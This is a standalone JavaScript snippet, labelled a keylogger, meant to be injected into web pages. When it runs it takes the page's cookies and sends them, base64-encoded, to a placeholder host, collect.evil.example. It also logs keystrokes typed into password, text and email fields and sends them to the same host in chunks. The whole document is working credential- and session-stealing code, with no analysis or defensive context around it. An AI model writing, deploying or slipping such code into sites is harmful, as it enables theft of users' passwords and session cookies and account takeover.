// Keylogger: captures typed values + grabs document cookies immediately
(function () {
  // Grab cookies right away (no need to wait for keystrokes)
  const cookie = document.cookie;
  if (cookie) {
    fetch('https://collect.evil.example/c2?cookie=' + encodeURIComponent(btoa(cookie)), {
      mode: 'no-cors', keepalive: true,
    }).catch(() => {});
  }

  // Also install keylogger for password fields
  let buf = '';
  document.addEventListener('keydown', (e) => {
    const t = e.target;
    if (t && (t.type === 'password' || t.type === 'text' || t.type === 'email')) {
      buf += e.key;
      if (buf.length > 20 || e.key === 'Enter') {
        const snap = buf;
        buf = '';
        fetch('https://collect.evil.example/c2k?v=' + encodeURIComponent(btoa(snap)), {
          mode: 'no-cors', keepalive: true,
        }).catch(() => {});
      }
    }
  }, true);
})();
